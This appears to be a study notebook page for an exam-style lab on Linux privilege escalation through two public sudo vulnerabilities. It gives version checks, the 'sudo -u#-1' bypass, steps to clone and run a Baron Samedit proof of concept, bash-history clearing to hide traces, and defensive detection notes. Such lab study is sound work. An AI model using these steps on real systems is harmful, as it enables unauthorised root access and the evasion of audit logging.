# Sudo CVE Exploits — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** The system has a vulnerable version of `sudo` installed (e.g., < 1.8.28 for Policy Bypass, or specific 1.8.x/1.9.x versions for Baron Samedit).
>
> **FLOW:** ENUMERATE → CHECK VERSION → MATCH CVE → EXPLOIT → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `sudo -V` → `sudo -l` → `cat /etc/lsb-release`
>
> **GOAL:** Bypass sudo restrictions or trigger a heap-based buffer overflow to gain an immediate `root` shell.

---

## 🎯 OBJECTIVE

Exploit known, critical vulnerabilities in the `sudo` binary to achieve privilege escalation. These exploits bypass traditional misconfiguration chaining by targeting fundamental flaws in `sudo`'s codebase, such as heap buffer overflows (Baron Samedit) or user ID parsing logic errors (Policy Bypass), providing direct paths to root.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Quick version and OS correlation check
sudo -V | head -n1
cat /etc/lsb-release

# Automated vulnerability check script
version=$(sudo -V 2>/dev/null | head -n1 | grep -oE "[0-9]+\.[0-9]+\.[0-9]+")
if echo "$version" | grep -qE "(1\.8\.(31|27|21)|1\.9\.[0-2])"; then
    echo "[!] VULNERABLE to CVE-2021-3156: $version"
fi
if echo "$version" | grep -qE "1\.[0-7]\.|1\.8\.(0|1[0-9]|2[0-7])"; then
    echo "[!] VULNERABLE to CVE-2019-14287: $version"
fi
```

## Manual

### Version & Access Analysis

```bash
# Detailed version info
sudo -V | grep -E "(version|release)"

# Check current sudo permissions
sudo -l
```

### OS Version Correlation

```bash
# Ubuntu/Debian specific
lsb_release -a
cat /etc/debian_version
cat /etc/os-release
```

> [!CHECK]  
> **Vulnerable Version Ranges:**
> - **CVE-2019-14287 (Policy Bypass):** All versions < 1.8.28. Requires *any* sudo access.
> - **CVE-2021-3156 (Baron Samedit):** 1.8.21–1.8.31p2, 1.9.0–1.9.5p1. Does *not* require sudo access, but requires specific OS/libc targets.
> 
> **Question:** Does the version match a known CVE, and do I have the prerequisites (sudo access for 14287, compiler for 3156)?

---

# 🧭 02 — DECISION TREE

```text
                     SUDO ENUMERATION
                          │
                          ▼
                 Check sudo version (sudo -V)
                          │
        ┌─────────────────┼─────────────────┐
        ▼                 ▼                 ▼
  Version < 1.8.28   Version 1.8.21-   Version not 
  (CVE-2019-14287)   1.8.31 / 1.9.x    matching known
        │            (CVE-2021-3156)   CVEs
        │                 │                 │
        ▼                 ▼                 ▼
  Do I have ANY    Is gcc/make      Move to other
  sudo access?     available?       vectors (SUID,
        │                 │          Cron, etc.)
       YES               YES
        │                 │
        ▼                 ▼
  sudo -u#-1       Clone, compile,
  <allowed_cmd>    and run exploit
        │                 │
        └────────┬────────┘
                 ▼
               ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — CVE-2019-14287 (Sudo Policy Bypass)

> [!WHEN]  
> `sudo` version is < 1.8.28, and the user has permission to run *any* command as *any* user except root (e.g., `(ALL, !root) /usr/bin/ncdu`). The vulnerability processes a negative user ID (`-1`) as UID 0 (root).

### CHECK

```bash
# Verify version
sudo -V | head -n1

# Verify sudo access
sudo -l
# Example: (ALL, !root) /usr/bin/ncdu
```

### EXPLOIT

```bash
# 1. Test the bypass with a simple command
sudo -u#-1 id
# Expected output: uid=0(root) gid=1000(user) groups=1000(user)

# 2. Escalate to a full root shell
sudo -u#-1 /bin/bash

# 3. (Alternative) If restricted to a specific binary (e.g., ncdu)
sudo -u#-1 /usr/bin/ncdu
# Once inside ncdu, press 'b' to spawn a shell in the current directory
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

---

## Attack Vector 2 — CVE-2021-3156 (Baron Samedit)

> [!WHEN]  
> `sudo` version is between 1.8.21–1.8.31p2 or 1.9.0–1.9.5p1. This is a heap-based buffer overflow that existed for over 10 years. It does *not* require sudo privileges to trigger, but requires compiling the exploit on the target (or a similar OS/libc environment).

### CHECK

```bash
# Verify version
sudo -V | head -n1
# Example: Sudo version 1.8.31

# Verify compiler availability
which gcc make
```

### EXPLOIT

```bash
# 1. Download the exploit (e.g., blasty's PoC)
git clone https://github.com/blasty/CVE-2021-3156.git
cd CVE-2021-3156

# 2. Compile the exploit
make

# 3. Check available targets
./sudo-hax-me-a-sandwich
# 0) Ubuntu 18.04.5 - sudo 1.8.21, libc-2.27
# 1) Ubuntu 20.04.1 - sudo 1.8.31, libc-2.31
# 2) Debian 10.0   - sudo 1.8.27, libc-2.28

# 4. Execute with the correct target ID
./sudo-hax-me-a-sandwich 1  # For Ubuntu 20.04
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
whoami /groups
cat /root/root.txt  # If applicable
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0).

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove compiled exploits and cloned repositories to maintain operational security and free up disk space.

### Remove Exploit Artifacts

```bash
# Remove Baron Samedit artifacts
rm -rf /tmp/CVE-2021-3156
rm -f /tmp/sudo-hax-me-a-sandwich

# Clear bash history if the exploit command was logged
history -c
history -w
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SUDO CVE EXPLOITATION
│
├── Sudo version < 1.8.28?
│      └── YES → sudo -u#-1 /bin/bash (or allowed command)
│
├── Sudo version 1.8.21-1.8.31 or 1.9.0-1.9.5?
│      └── YES → Clone CVE-2021-3156 → make → ./sudo-hax-me-a-sandwich <target_id>
│
├── Exploit crashed? (Baron Samedit)
│      └── YES → Verify OS/libc version matches exploit target exactly
│
└── Root shell obtained?
       └── YES → Verify → Delete exploit directory
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check sudo version|`sudo -V \| head -n1`|
|Check sudo permissions|`sudo -l`|
|Test CVE-2019-14287|`sudo -u#-1 id`|
|Exploit CVE-2019-14287|`sudo -u#-1 /bin/bash`|
|Check CVE-2021-3156 targets|`./sudo-hax-me-a-sandwich`|
|Exploit CVE-2021-3156|`./sudo-hax-me-a-sandwich <target_id>`|
|Verify root access|`id` / `whoami`|
|Clean up repo|`rm -rf CVE-2021-3156`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|CVE-2019-14287 Bypass|Audit logs showing `sudo` executions with `-u#-1` or negative UIDs|Update `sudo` to >= 1.8.28 immediately|
|CVE-2021-3156 Overflow|Kernel logs showing `sudo` crashes/segfaults; unexpected root shells|Update `sudo` to >= 1.9.5p2; apply vendor security patches|
|Exploit Compilation|Process monitoring showing `gcc`/`make` execution by non-root users|Restrict compiler access on production; mount `/tmp` as `noexec`|
|Binary Tampering|File Integrity Monitoring (FIM) alerts on `/usr/bin/sudo`|Ensure `/usr/bin/sudo` is owned by root with strict permissions (4755)|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "sudo is installed."**
> 
> The vulnerability is **a specific, unpatched flaw in the `sudo` binary's codebase that allows memory corruption or logic bypass, completely subverting its intended access control model.**

> [!TLDR]  
> **1. Run `sudo -V` → 2. Match version to CVE → 3. If < 1.8.28, try `sudo -u#-1` → 4. If 1.8.21-1.8.31, compile & run Baron Samedit → 5. Verify root → 6. Clean up.**

> [!WARNING]  
> **Baron Samedit (CVE-2021-3156) is highly OS and libc dependent.** Running the wrong target ID or running it on an untested kernel/libc combination has a high probability of crashing the `sudo` process or the entire system. Always verify the exact OS and `sudo` version before selecting a target.
>

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

